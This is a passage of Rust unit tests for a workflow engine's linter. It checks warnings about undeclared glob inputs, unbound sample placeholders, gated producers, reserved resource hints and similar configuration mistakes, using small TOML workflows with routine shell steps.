            name = "test"

            [config]
            run_qc = false

            [[rules]]
            name = "never_runs"
            when = "config.run_qc"
            shell = "echo data > sra/x.fastq"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(
            !diagnostics.iter().any(|d| d.code == "W019"),
            "a rule whose gate evaluates false can never execute: {diagnostics:?}"
        );
    }

    #[test]
    fn lint_w019_for_transform_map_without_outputs() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "split_qc"

            [rules.transform]
            split = { by = "chr", values = ["1", "2"] }
            map = "echo processing {chr}"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(
            diagnostics.iter().any(|d| d.code == "W019"),
            "a transform rule executes `map` but declares no outputs — it must warn: {diagnostics:?}"
        );
    }

    #[test]
    fn lint_w019_suggestion_matches_new_semantics() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "produce"
            shell = "echo data > sra/x.fastq"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        let w019 = diagnostics
            .iter()
            .find(|d| d.code == "W019")
            .expect("shell rule without outputs and without dependents must warn");
        let suggestion = w019.suggestion.as_deref().unwrap_or_default();
        assert!(
            suggestion.contains("declare output = [...]"),
            "the suggestion must lead with declaring outputs, got: {suggestion}"
        );
        assert!(
            !suggestion.contains("every consumer"),
            "the old suggestion ('add depends_on to every consumer') could not silence \
             the warning once dependents skip it: {suggestion}"
        );
    }

    // ---- W035: Shell glob reads outside declared inputs ----

    #[test]
    fn lint_glob_reads_outside_declared_inputs_fires_w035() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "merge"
            output = ["merged.counts.txt"]
            shell = "cat stats/*.count.txt > merged.counts.txt"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        let w035: Vec<_> = diagnostics.iter().filter(|d| d.code == "W035").collect();
        assert_eq!(
            w035.len(),
            1,
            "one glob read must yield exactly one W035: {diagnostics:?}"
        );
        assert_eq!(w035[0].rule.as_deref(), Some("merge"));
        assert!(
            w035[0].message.contains("stats/*.count.txt"),
            "the message must name the offending glob, got: {}",
            w035[0].message
        );
        let suggestion = w035[0].suggestion.as_deref().unwrap_or_default();
        assert!(
            suggestion.contains("input = [") && suggestion.contains("expand_inputs"),
            "the suggestion must offer glob inputs and expand_inputs, got: {suggestion}"
        );
    }

    #[test]
    fn lint_no_w035_when_glob_inputs_declared() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "merge"
            input = ["stats/*.count.txt"]
            output = ["merged.counts.txt"]
            shell = "cat stats/*.count.txt > merged.counts.txt"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(
            !diagnostics.iter().any(|d| d.code == "W035"),
            "a declared glob input creates real DAG edges — no warning: {diagnostics:?}"
        );
    }

    #[test]
    fn lint_no_w035_when_condition_is_false() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "merge"
            when = "false"
            output = ["merged.counts.txt"]
            shell = "cat stats/*.count.txt > merged.counts.txt"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(
            !diagnostics.iter().any(|d| d.code == "W035"),
            "a rule with when = \"false\" can never execute — the glob is moot: {diagnostics:?}"
        );
    }

    #[test]
    fn lint_no_w035_when_expand_inputs_declared() {
        // Inline table must stay on ONE line — TOML inline tables cannot
        // span lines.
        let toml = r#"
            [workflow]
            name = "test"

            [[sample_groups]]
            name = "cohort"
            samples = ["S1", "S2"]

            [[rules]]
            name = "merge"
            expand_inputs = [{ pattern = "stats/{sample}.count.txt", variables = { sample = "config.samples_list" } }]
            output = ["merged.counts.txt"]
            shell = "cat stats/*.count.txt > merged.counts.txt"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(
            !diagnostics.iter().any(|d| d.code == "W035"),
            "expand_inputs is the documented fan-in fix for gather steps — no warning: {diagnostics:?}"
        );
    }

    #[test]
    fn lint_no_w035_for_cleanup_and_find_patterns() {
        // Flag-argument patterns (`-name '*.tmp'`) and cleanup `rm` commands
        // are not data reads — they must stay silent.
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "cleanup"
            output = ["done.txt"]
            shell = "rm -rf build/* && find data -name '*.tmp' -delete && touch done.txt"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(
            !diagnostics.iter().any(|d| d.code == "W035"),
            "rm targets and find -name pattern arguments are not data reads: {diagnostics:?}"
        );
    }

    #[test]
    fn lint_no_w035_when_input_groups_declared() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "merge"
            input_groups = [{ pattern = "stats/{sample}.count.txt", group_by = "sample" }]
            output = ["merged.counts.txt"]
            shell = "cat stats/*.count.txt > merged.counts.txt"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(
            !diagnostics.iter().any(|d| d.code == "W035"),
            "input_groups declare where the files come from — no warning: {diagnostics:?}"
        );
    }

    #[test]
    fn lint_no_w035_when_input_function_declared() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "merge"
            input_function = "get_inputs"
            output = ["merged.counts.txt"]
            shell = "cat stats/*.count.txt > merged.counts.txt"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(
            !diagnostics.iter().any(|d| d.code == "W035"),
            "input_function suppresses the glob-only heuristic (W035) — but W036 must fire instead: {diagnostics:?}"
        );
    }

    // ---- W036: input_function declared but never called ----
    // The engine parses `input_function` and carries it through
    // round-trips and impact fingerprints, but nothing resolves inputs
    // dynamically at run time — the field's only effect today is to
    // suppress W035, which reads like the engine will fill the input
    // list later and it never will. W036 says so at lint time (issue
    // #1013 E3).

    #[test]
    fn lint_w036_flags_declared_but_uncallable_input_function() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "merge"
            input_function = "get_inputs"
            output = ["merged.counts.txt"]
            shell = "cat stats/*.count.txt > merged.counts.txt"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        let w036: Vec<_> = diagnostics.iter().filter(|d| d.code == "W036").collect();
        assert_eq!(w036.len(), 1, "exactly one W036: {diagnostics:?}");
        assert_eq!(w036[0].rule.as_deref(), Some("merge"));
        assert!(
            w036[0].message.contains("get_inputs"),
            "message names the declared function: {}",
            w036[0].message
        );
        assert!(
            w036[0].message.contains("no dynamic input resolution"),
            "message states the actual engine behavior: {}",
            w036[0].message
        );
    }

    #[test]
    fn lint_no_w036_without_input_function() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "plain"
            input = ["in.txt"]
            output = ["out.txt"]
            shell = "cat in.txt > out.txt"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(
            !diagnostics.iter().any(|d| d.code == "W036"),
            "no input_function declared — no W036: {diagnostics:?}"
        );
    }

    // ---- W037: resource_hint.runtime / io_bound parsed but not consumed ----
    // The memory estimator reads only `input_size` and `memory_scale`;
    // `runtime` and `io_bound` are reserved knobs with no scheduler
    // behavior behind them. W037 names the gap at lint time (issue
    // #1013 E7).

    #[test]
    fn lint_w037_flags_reserved_resource_hint_fields() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "align"
            input = ["reads.fq"]
            output = ["aligned.bam"]
            shell = "bwa mem reads.fq > aligned.bam"

            [rules.resource_hint]
            input_size = "medium"
            memory_scale = 2.0
            runtime = "slow"
            io_bound = false
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        let w037: Vec<_> = diagnostics.iter().filter(|d| d.code == "W037").collect();
        assert_eq!(w037.len(), 1, "exactly one W037: {diagnostics:?}");
        assert_eq!(w037[0].rule.as_deref(), Some("align"));
        assert!(
            w037[0].message.contains("runtime and io_bound"),
            "message names both reserved fields: {}",
            w037[0].message
        );
        assert!(
            w037[0].message.contains("input_size and memory_scale"),
            "message states what IS consumed: {}",
            w037[0].message
        );
    }

    #[test]
    fn lint_w037_names_only_the_declared_reserved_field() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "fastqc"
            input = ["sample.fq"]
            output = ["fastqc.html"]
            shell = "fastqc sample.fq"

            [rules.resource_hint]
            runtime = "fast"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        let w037: Vec<_> = diagnostics.iter().filter(|d| d.code == "W037").collect();
        assert_eq!(w037.len(), 1, "exactly one W037: {diagnostics:?}");
        assert!(
            w037[0].message.contains("runtime")
                && !w037[0].message.contains("and io_bound")
                && !w037[0].message.contains("io_bound"),
            "message names only runtime: {}",
            w037[0].message
        );
    }

    #[test]
    fn lint_no_w037_with_only_consumed_hint_fields() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "align"
            input = ["reads.fq"]
            output = ["aligned.bam"]
            shell = "bwa mem reads.fq > aligned.bam"

            [rules.resource_hint]
            input_size = "large"
            memory_scale = 4.0
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(
            !diagnostics.iter().any(|d| d.code == "W037"),
            "only consumed hint fields — no W037: {diagnostics:?}"
        );
    }

    // ---- W038: format_hint parsed but not consumed ----
    // No I/O optimization or validation reads format_hint; only staging_mode
    // delivers real FIFO staging — and `pipe = true` IS consumed: since #997
    // it defaults the rule to `staging_mode = "stream_fifo"` for remote
    // inputs, so it stays lint-silent (issue #1013 E4/E5, corrected after
    // af4929c53 landed effective_staging_mode()).

    #[test]
    fn lint_w038_flags_format_hint_only() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "align"
            input = ["reads.fq"]
            output = ["aligned.bam"]
            shell = "bwa mem reads.fq > aligned.bam"
            format_hint = ["fastq", "bam"]
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        let w038: Vec<_> = diagnostics.iter().filter(|d| d.code == "W038").collect();
        assert_eq!(w038.len(), 1, "exactly one W038: {diagnostics:?}");
        assert_eq!(w038[0].rule.as_deref(), Some("align"));
        assert!(
            w038[0].message.contains("format_hint") && !w038[0].message.contains("pipe"),
            "message names only format_hint: {}",
            w038[0].message
        );
    }

    #[test]
    fn lint_w038_does_not_flag_pipe_alone() {
        // `pipe = true` is consumed since #997: effective_staging_mode()
        // maps it to StreamFifo for remote inputs — flagging it would
        // false-positive on exactly the rules it benefits.
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "qc"
            input = ["sample.fq"]
            output = ["qc.html"]
            shell = "fastqc sample.fq"
            pipe = true
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(
            !diagnostics.iter().any(|d| d.code == "W038"),
            "pipe selects real staging behavior — no W038: {diagnostics:?}"
        );
    }

    #[test]
    fn lint_no_w038_without_reserved_io_directives() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "align"
            input = ["reads.fq"]
            output = ["aligned.bam"]
            shell = "bwa mem reads.fq > aligned.bam"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(
            !diagnostics.iter().any(|d| d.code == "W038"),
            "no reserved I/O directives — no W038: {diagnostics:?}"
        );
    }

    // ---- cache_key is now consulted (issue #194 §2.3) — the former W026 ----
    // lint was removed when content-addressed reuse became real; a rule
    // declaring `cache_key` must stay lint-silent.

    #[test]
    fn lint_cache_key_is_consulted_and_silent() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "step1"
            output = ["out.txt"]
            shell = "echo hi > out.txt"
            cache_key = "my-content-key"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(
            !diagnostics.iter().any(|d| d.code == "W026"),
            "W026 was removed with the cache_key implementation: {diagnostics:?}"
        );
    }

    // ---- W025: Deprecated rule-level threads/memory (issue #142 M12) ----

    #[test]
    fn lint_w025_flags_deprecated_rule_level_threads_memory() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "step1"
            output = ["out.txt"]
            shell = "echo hi > out.txt"
            threads = 4
            memory = "8G"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        let w025 = diagnostics
            .iter()
            .find(|d| d.code == "W025")
            .expect("rule-level threads/memory must be flagged (issue #142 M12)");
        assert_eq!(w025.rule.as_deref(), Some("step1"));
        let suggestion = w025.suggestion.as_deref().unwrap_or_default();
        assert!(
            suggestion.contains("resources"),
            "the suggestion must point at [rules.resources], got: {suggestion}"
        );
    }

    #[test]
    fn lint_w025_silent_for_resources_block() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "step1"
            output = ["out.txt"]
            shell = "echo hi > out.txt"

            [rules.resources]
            threads = 4
            memory = "8G"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(
            !diagnostics.iter().any(|d| d.code == "W025"),
            "resources-block keys must not be flagged"
        );
    }

    // W031 (issue #319): a consumer that reads the output of a when-gated
    // producer, without a when gate of its own, leaves the
    // consumer's inputs unresolvable at plan time whenever the gate is off
    // (live: rnaseq multiqc vs pseudo-aligner producers, clindet tumor-only
    // vs paired-only metrics, eager hostremoval vs mapper-gated outputs).
    fn w031_count(diagnostics: &[Diagnostic]) -> usize {
        diagnostics.iter().filter(|d| d.code == "W031").count()
    }

    fn w034_count(diagnostics: &[Diagnostic]) -> usize {
        diagnostics.iter().filter(|d| d.code == "W034").count()
    }

    #[test]
    fn lint_w034_flags_out_of_range_indices_but_not_in_range() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "caller"
            input = ["a.tsv", "b.tsv"]
            output = ["out.vcf"]
            shell = "call {input[5]} {input[5]} {output[3]} > {output}"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert_eq!(
            w034_count(&diagnostics),
            2,
            "{{input[5]}} twice must dedup to one diagnostic and {{output[3]}} add a second: \
             {diagnostics:?}"
        );
        let hit = diagnostics.iter().find(|d| d.code == "W034").unwrap();
        assert_eq!(hit.rule.as_deref(), Some("caller"));
        assert!(
            hit.message.contains("{input[5]}") && hit.message.contains("only 2 inputs"),
            "message must name the token and the declared count: {}",
            hit.message
        );
        assert!(
            diagnostics
                .iter()
                .filter(|d| d.code == "W034")
                .any(|d| d.message.contains("{output[3]}")),
            "the output family must be checked too: {diagnostics:?}"
        );
    }

    #[test]
    fn lint_w034_allows_in_range_and_bare_placeholders() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "caller"
            input = ["a.tsv", "b.tsv"]
            output = ["out.vcf"]
            shell = "call {input} {input[0]} {input[1]} {output} {output[0]} > {output}"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert_eq!(
            w034_count(&diagnostics),
            0,
            "in-range indices and the bare forms are all substitutable: {diagnostics:?}"
        );
    }

    #[test]
    fn lint_w034_flags_named_key_on_list_input() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "caller"
            input = ["tumor.bam", "normal.bam"]
            output = ["out.vcf"]
            shell = "call --tumor {input.tumor} {input} > {output}"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert_eq!(
            w034_count(&diagnostics),
            1,
            "named access needs a map-form declaration; list inputs have no keys: {diagnostics:?}"
        );
    }

    #[test]
    fn lint_w034_flags_unknown_map_key_but_allows_known() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "caller"
            input = { normal = "data/{sample}_N.bam", tumor = "data/{sample}_T.bam" }
            output = ["out.vcf"]
            shell = "call --tumor {input.tumer} --normal {input.normal} > {output}"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert_eq!(
            w034_count(&diagnostics),
            1,
            "a typo'd map key must warn while declared keys pass: {diagnostics:?}"
        );
        let hit = diagnostics.iter().find(|d| d.code == "W034").unwrap();
        assert!(
            hit.message.contains("{input.tumer}"),
            "message must name the unknown token: {}",
            hit.message
        );
        let suggestion = hit.suggestion.as_deref().unwrap_or("");
        assert!(
            suggestion.contains("normal, tumor"),
            "suggestion must list the sorted declared keys: {suggestion}"
        );
    }

    #[test]
    fn lint_w034_ignores_comment_lines() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "caller"
            input = ["a.tsv"]
            output = ["out.vcf"]
            shell = """
                # {input[9]} would interpolate the glob-annotated pattern
                call {input} > {output}
            """
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert_eq!(
            w034_count(&diagnostics),
            0,
            "comments are prose, not executed code — same rule as the runtime guard: \
             {diagnostics:?}"
        );
    }

    fn w039_count(diagnostics: &[Diagnostic]) -> usize {
        diagnostics.iter().filter(|d| d.code == "W039").count()
    }

    #[test]
    fn lint_w039_flags_unrecognized_namespace_with_did_you_mean() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "batcher"
            input = ["a.tsv"]
            output = ["out.tsv"]
            shell = "process --batch {metadata.batch} > {output}"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert_eq!(
            w039_count(&diagnostics),
            1,
            "a dotted namespace typo must warn exactly once: {diagnostics:?}"
        );
        let hit = diagnostics.iter().find(|d| d.code == "W039").unwrap();
        assert_eq!(hit.rule.as_deref(), Some("batcher"));
        assert!(
            hit.message.contains("{metadata.batch}"),
            "message must name the offending token: {}",
            hit.message
        );
        let suggestion = hit.suggestion.as_deref().unwrap_or("");
        assert!(
            suggestion.contains("{meta.batch}"),
            "prefix-extended typo gets a did-you-mean hint: {suggestion}"
        );
    }

    #[test]
    fn lint_w039_allows_all_recognized_namespaces() {
        let toml = r#"
            [workflow]
            name = "test"
            [config]
            genome = "hg38"

            [[rules]]
            name = "everything"
            input = { reference = "ref.fa" }
            output = ["out.tsv"]
            params = { threads = 4 }
            shell = """
                echo {config.reference} {params.threads} {wildcard.sample} \
                    {meta.sample_id} {values.item} {input.reference} {output}
            """
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert_eq!(
            w039_count(&diagnostics),
            0,
            "all seven recognized namespaces must stay silent in W039: {diagnostics:?}"
        );
    }

    #[test]
    fn lint_w039_ignores_shell_text_and_numeric_braces() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "awk_user"
            input = ["a.tsv"]
            output = ["out.tsv"]
            shell = """
                awk '{print $1}' {input} | sort > {output}
                # {comments.look.like} this in comment lines
            """
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert_eq!(
            w039_count(&diagnostics),
            0,
            "awk brace text has whitespace inside braces and numeric braces are not \
             references; comment prose is stripped — none of these are W039: {diagnostics:?}"
        );
    }

    #[test]
    fn lint_w039_flags_truncated_namespace() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "trunc"
            input = ["a.tsv"]
            output = ["out.tsv"]
            shell = "echo {conf.mode} > {output}"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert_eq!(w039_count(&diagnostics), 1, "{diagnostics:?}");
        let hit = diagnostics.iter().find(|d| d.code == "W039").unwrap();
        let suggestion = hit.suggestion.as_deref().unwrap_or("");
        assert!(
            suggestion.contains("{config.mode}"),
            "truncated namespace typo also gets a did-you-mean hint: {suggestion}"
        );
    }

    #[test]
    fn lint_w039_ignores_comment_lines() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "annotator"
            input = ["a.tsv"]
            output = ["out.vcf"]
            shell = """
                # {metadata.batch} is set by the caller upstream
                call {input} > {output}
            """
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert_eq!(
            w039_count(&diagnostics),
            0,
            "comments are prose, not executed code — same rule as W034: {diagnostics:?}"
        );
    }

    #[test]
    fn lint_w041_flags_meta_reference_without_sample_domain() {
        // Issue #1078 F1: the live TRUST4 rule. `{meta.bam_genomic}` in
        // input/output and no sample-domain binding anywhere — the rule
        // runs once and the token is unbound.
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "trust4"
            input = ["{meta.bam_genomic}"]
            output = ["calls/{meta.case_id}.tsv"]
            shell = "trust4 {input[0]} > {output[0]}"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert_eq!(w041_count(&diagnostics), 1, "{diagnostics:?}");
        let hit = diagnostics.iter().find(|d| d.code == "W041").unwrap();
        assert!(hit.message.contains("{meta."), "{}", hit.message);
        assert!(
            hit.suggestion
                .as_deref()
                .unwrap_or("")
                .contains("singleton"),
            "the opt-out must be named: {:?}",
            hit.suggestion
        );
    }

    #[test]
    fn lint_w041_flags_sample_reference_only_in_log() {
        // The issue's second half: `{sample}` in log/shell does not bind a
        // sample domain when input/output carry no fan-out token.
        let toml = r#"
            [workflow]
            name = "test"

            [[sample_groups]]
            name = "cohort"
            samples = ["S1", "S2"]

            [[rules]]
            name = "trust4"
            input = ["reads.fq"]
            output = ["calls.tsv"]
            log = "logs/{sample}.log"
            shell = "trust4 {input[0]} > {output[0]}"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert_eq!(w041_count(&diagnostics), 1, "{diagnostics:?}");
        let hit = diagnostics.iter().find(|d| d.code == "W041").unwrap();
        assert_eq!(hit.rule.as_deref(), Some("trust4"));
    }

    #[test]
    fn lint_w041_flags_input_only_meta_even_with_a_sample_domain() {
        // Only an OUTPUT meta reference implies a fan-out (issue #1078 F1):
        // with a constant output, an input-only meta reference stays
        // unbound and must be reported.
        let toml = r#"
            [workflow]
            name = "test"

            [[sample_groups]]
            name = "cohort"
            samples = ["S1", "S2"]

            [[rules]]
            name = "report"
            input = ["{meta.bam_genomic}"]
            output = ["report.tsv"]
            shell = "report {input[0]} > {output[0]}"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert_eq!(w041_count(&diagnostics), 1, "{diagnostics:?}");
    }

    #[test]
    fn lint_w041_singleton_does_not_hide_a_sample_reference() {
        // `singleton = true` is the constant-METADATA opt-out; a `{sample}`
        // survivor has no value in any one-instance rule (issue #1078 M4).
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "bad"
            singleton = true
            input = ["raw/{sample}.fq"]
            output = ["out.tsv"]
            shell = "tool {input[0]} > {output[0]}"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert_eq!(w041_count(&diagnostics), 1, "{diagnostics:?}");
    }

    #[test]
    fn lint_w041_treats_a_declared_sample_pattern_as_a_source() {
        // Issue #1078 H4: linting in CI/editor without the data mounted must
        // not recommend the `sample_pattern` the workflow already declares.
        let toml = r#"
            [workflow]
            name = "test"
            sample_pattern = "data/{sample}.txt"

            [[rules]]
            name = "step"
            input = ["raw/{sample}.fq"]
            output = ["out/{sample}.tsv"]
            shell = "tool {input[0]} > {output[0]}"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert_eq!(w041_count(&diagnostics), 0, "{diagnostics:?}");
    }

    #[test]
    fn lint_w041_scatter_binds_its_own_variable_only() {
        // Issue #1078 M4: a scatter over `group` binds `{group}` but not
        // `{sample}`; a scatter over `pair_id` must not hide an unbound
        // `{sample}`.
        let bound = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "per_group"
            output = ["{group}.tsv"]
            shell = "tool > {output[0]}"
            scatter = { variable = "group", values = ["g1", "g2"] }
        "#;
        let config = WorkflowConfig::parse(bound).unwrap();
        assert_eq!(
            w041_count(&lint_format(&config, None)),
            0,
            "the scatter variable binds its own token"
        );

        let unbound = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "per_pair"
            output = ["{pair_id}.tsv"]
            shell = "tool {sample} > {output[0]}"
            scatter = { variable = "pair_id", values = ["p1", "p2"] }
        "#;
        let config = WorkflowConfig::parse(unbound).unwrap();
        assert_eq!(
            w041_count(&lint_format(&config, None)),
            1,
            "a scatter over pair_id must not hide an unbound {{sample}}"
        );
    }

    #[test]
    fn lint_w041_scans_script_and_param_values() {
        // Issue #1078 M5: the issue says "anywhere"; a script path or a
        // params value carrying an unbound token must be reported too.
        let script = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "scripted"
            script = "scripts/{sample}.sh"
            output = ["out.tsv"]
        "#;
        let config = WorkflowConfig::parse(script).unwrap();
        assert_eq!(w041_count(&lint_format(&config, None)), 1);

        let param = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "param"
            output = ["out.tsv"]
            shell = "tool --sample {params.sample} > {output[0]}"
            [rules.params]
            sample = "{sample}"
        "#;
        let config = WorkflowConfig::parse(param).unwrap();
        assert_eq!(w041_count(&lint_format(&config, None)), 1);
    }

    #[test]
    fn lint_w041_singleton_opt_out() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "report"
            singleton = true
            input = ["{meta.bam_genomic}"]
            output = ["report.tsv"]
            shell = "report {input[0]} > {output[0]}"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert_eq!(w041_count(&diagnostics), 0, "{diagnostics:?}");
    }

    #[test]
    fn lint_w041_silent_for_bound_sample_domain() {
        let toml = r#"
            [workflow]
            name = "test"

            [[sample_groups]]
            name = "cohort"
            samples = ["S1", "S2"]

            [[rules]]
            name = "trim"
            input = ["raw/{sample}.fq"]
            output = ["trimmed/{sample}.fq"]
            shell = "cutadapt {input[0]} > {output[0]}"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert_eq!(w041_count(&diagnostics), 0, "{diagnostics:?}");
    }

    #[test]
    fn lint_w041_ignores_shell_parameter_expansion() {
        // F7: `${sample}` is the shell's own variable syntax, not an
        // engine placeholder — it must never trigger W041.
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "post"
            input = ["a.bam"]
            output = ["b.bam"]
            shell = "sample=post; echo ${sample} ${meta.id} > {output[0]}"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert_eq!(w041_count(&diagnostics), 0, "{diagnostics:?}");
    }

    fn w041_count(diagnostics: &[Diagnostic]) -> usize {
        diagnostics.iter().filter(|d| d.code == "W041").count()
    }

    #[test]
    fn lint_w031_flags_ungated_consumer_of_gated_producer() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "salmon_quant"
            when = "config.pseudo_aligner == 'salmon'"
            output = ["pseudo/{sample}/quant.sf"]
            shell = "salmon quant"

            [[rules]]
            name = "multiqc"
            input = ["pseudo/{sample}/quant.sf"]
            output = ["multiqc_report.html"]
            shell = "multiqc ."
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert_eq!(
            w031_count(&diagnostics),
            1,
            "ungated consumer of a when-gated producer must warn exactly once: {diagnostics:?}"
        );
        let hit = diagnostics.iter().find(|d| d.code == "W031").unwrap();
        assert_eq!(hit.rule.as_deref(), Some("multiqc"));
        assert!(
            hit.message.contains("salmon_quant") && hit.message.contains("quant.sf"),
            "message must name the producer and the matched output: {}",
            hit.message
        );
    }

    #[test]
    fn lint_w031_flags_expand_inputs_consumer() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "salmon_quant"
            when = "config.pseudo_aligner == 'salmon'"
            output = ["pseudo/{sample}/quant.sf"]
            shell = "salmon quant"

            [[rules]]
            name = "multiqc"
            output = ["multiqc_report.html"]
            expand_inputs = [{ pattern = "pseudo/{sample}/quant.sf", variables = { sample = "config.samples" } }]
            shell = "multiqc ."
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert_eq!(
            w031_count(&diagnostics),
            1,
            "expand_inputs templates must be matched like input templates: {diagnostics:?}"
        );
    }

    #[test]
    fn lint_w031_flags_output_pattern_producer() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "discover_sets"
            when = "config.run_discovery == true"
            output_pattern = "sets/{set}.txt"
            shell = "discover"

            [[rules]]
            name = "combine_sets"
            input = ["sets/{set}.txt"]
            output = ["combined.txt"]
            shell = "cat {input} > {output}"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert_eq!(
            w031_count(&diagnostics),
            1,
            "a when-gated producer's output_pattern must warn unmatched consumers: {diagnostics:?}"
        );
    }

    #[test]
    fn lint_w033_flags_output_collision_between_rules() {
        // Wildcards with different names over the same template must
        // collide (the dormant DAG check missed this pair).
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "caller_a"
            output = ["variants/{smp}.vcf"]
            shell = "call_a {smp} > {output}"

            [[rules]]
            name = "caller_b"
            output = ["variants/{sample}.vcf"]
            shell = "call_b {sample} > {output}"
